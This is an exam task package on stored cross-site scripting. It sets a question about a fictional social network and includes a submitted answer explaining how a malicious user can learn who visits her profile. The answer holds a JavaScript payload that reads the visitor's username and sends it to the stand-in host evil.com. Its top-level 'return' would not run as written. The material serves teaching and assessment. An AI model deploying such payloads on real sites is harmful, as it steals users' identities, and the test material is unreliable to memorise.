# Earlier parts of this exam question

This question has earlier parts, already answered. The parts below were judged relevant to the part you are answering now. Each gives that part's question and the answer that was submitted for it. The problem setup they establish applies to your part too. Earlier parts not shown were judged irrelevant; do not assume they did not exist.

## Earlier part 1

You are taking a written university "Network Security" exam.

# Topic: Cross Site Scripting (XSS) (7 points)

## Problem context

friendly.com is a social network website with the following properties:
- A user cannot know who visited his profile.
- When a user logs in, his username is displayed for him at the corner of the page.
- The logout button leads to friendly.com/logout which logs the user out.

Eve, a malicious and curious user, discovered that she can include HTML content in the *about me* section of her profile page that is displayed to users who view her profile.

## Question A: Privacy Violation (2 points)

How can Eve discover the usernames of the users visiting her profile?

## How to submit

Write your complete answer to `/app/answers/A.md` in Markdown (LaTeX or Unicode math is fine). Give rigorous reasoning for each claim, as in a written exam. Only this file is graded.


### Answer submitted for part 1

# Answer A: Privacy Violation (2 points)

Eve can exploit the fact that the *about‑me* field is rendered as raw HTML and therefore executes JavaScript in the browser of anyone who visits her profile.  The following steps outline a concrete XSS‑based attack that reveals the usernames of the visiting users.

---

## 1. Inject a malicious script

Eve writes the following snippet in the *about‑me* section of her profile (the HTML is stored unchanged by the server and later inserted into the profile page of the visitor):

```html
<script>
  // 1. Locate the element that shows the logged‑in username.
  //    Assume the username is rendered in an element with id="username"
  const userEl = document.getElementById('username');
  if (!userEl) return; // no logged‑in user – nothing to steal
  const username = userEl.textContent.trim();

  // 2. Exfiltrate the captured username to Eve’s server.
  //    A simple GET request to an image URL is enough – it works without CORS.
  const img = new Image();
  img.src = 'https://evil.com/collect?u=' + encodeURIComponent(username);
</script>
```

*Why it works:* The script runs in the context of the victim’s browser (same‑origin with `friendly.com`), so it can read any DOM element on the page, including the corner element that displays the current user’s name.  The `Image` object triggers a GET request to `evil.com` (controlled by Eve) and the query string carries the harvested username.  Because the request is a simple image load, the browser does not enforce the same‑origin policy, and the attacker can receive the data on her server.

---

## 2. Reasoning about each claim

| Claim | Justification |
|-------|---------------|
| **Eve can inject arbitrary HTML/JS** | The problem statement explicitly says Eve can “include HTML content in the *about me* section … that is displayed to users who view her profile.”  No sanitisation is assumed, therefore `<script>` tags execute. |
| **The logged‑in username is accessible in the DOM** | The site displays the username for the logged‑in user in a visible corner.  Anything rendered in a web page is part of the DOM, and client‑side JavaScript can read `textContent` of any element that is not protected by `Content‑Security‑Policy` (which the problem does not mention). |
| **An attacker‑controlled server can receive the data** | Loading an external image (`new Image().src = …`) creates an HTTP GET request to the supplied URL.  The request includes all query parameters, allowing Eve to capture the username on her server without needing CORS or `fetch`. |
| **The attack does not require any user interaction** | The script runs automatically when the profile page finishes loading; no click or other event is needed. |

---

## 3. Result

Whenever a logged‑in user visits Eve’s profile, the injected script reads the displayed username from the page and silently sends it to `evil.com`.  By logging the incoming requests, Eve obtains a complete list of usernames of all visitors, thereby violating the privacy property that “a user cannot know who visited his profile.”

---

**Therefore, the described XSS payload enables Eve to discover the usernames of the users visiting her profile.**
